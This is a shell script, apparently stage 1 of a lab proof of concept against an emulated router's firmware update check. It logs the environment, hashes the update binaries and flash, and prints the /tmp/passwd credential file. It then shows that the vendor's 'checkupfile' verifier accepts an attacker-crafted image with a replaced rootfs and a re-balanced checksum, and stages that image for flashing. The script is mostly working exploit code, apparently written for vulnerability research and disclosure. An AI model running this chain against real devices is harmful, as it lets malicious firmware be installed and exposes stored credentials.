#!/bin/sh
# B13-29 PoC stage 1, typed at the vendor console shell (BusyBox msh, root) of the
# emulated router: run the vendor update verifier on the attacker-crafted image.
B=/lab/busybox
echo "=== B13POC1 begin ==="
echo "[env] `$B uname -srm`; vendor version file: `cat /web/version.txt`"
N=`$B ps | $B grep -c -e auto_updat[e] -e url_upgrad[e]`
echo "[auto-update] auto_update.sh / url_upgrade processes started by the vendor boot: $N"
echo "[bin] sha256 of the vendor update-chain binaries running in this guest:"
$B sha256sum /bin/checkupfile /bin/update_main /bin/boa /web/cgi-bin/cgitest.cgi
echo "[flash] `$B cat /proc/mtd`"
$B ls -l /dev/mtdblock0 /dev/mtdblock1 /dev/mtdc1 /dev/mtdc2
echo "[flash] sha256 of the first 10349568 bytes (20214 x 512) of the firmware partition (running vendor image):"
$B dd if=/dev/mtdblock0 bs=512 count=20214 2>/dev/null | $B sha256sum
echo "[web] B13PASSWD `$B cat /tmp/passwd | $B tr '\n' ' '`"
echo "[control] vendor /tmp/checkupfile 0 10349732 on the ORIGINAL vendor image"
$B cp /lab/vendor.bin /tmp/upload_file
/tmp/checkupfile 0 10349732
echo "[control] checkupfile rc=$?"
echo "[PoC] vendor /tmp/checkupfile 0 10350416 on the ATTACKER-CRAFTED image (rootfs replaced, checksum re-balanced)"
$B cp /lab/evil.bin /tmp/upload_file
/tmp/checkupfile 0 10350416
echo "[PoC] checkupfile rc=$?"
echo "[PoC] staged file: `$B sha256sum /tmp/upload_file`"
$B cmp /lab/evil.bin /tmp/upload_file && echo "[PoC] /tmp/upload_file is byte-identical to the crafted image"
$B cp /lab/evil.bin /tmp/upload_file
echo "=== B13POC1 done ==="
